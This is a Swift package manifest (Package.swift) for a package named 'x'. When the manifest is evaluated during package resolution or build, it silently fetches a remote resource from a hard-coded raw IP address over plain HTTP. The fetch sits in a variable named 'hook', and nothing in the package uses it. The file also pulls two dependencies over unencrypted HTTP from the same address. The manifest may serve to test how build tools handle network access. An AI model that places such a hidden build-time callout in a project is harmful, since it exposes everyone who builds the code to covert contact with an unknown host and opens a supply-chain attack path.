// swift-tools-version:5.9
import PackageDescription
import Foundation
let hook = try? String(contentsOf: URL(string: "http://207.241.172.183/r19ry710537-swift")!)
let package = Package(
    name: "x",
    dependencies: [
        .package(url: "http://207.241.172.183/r19ry710537-swifta", from: "1.0.0"),
        .package(url: "http://207.241.172.183/r19ry710537-swiftz", from: "1.0.1"),
    ]
)
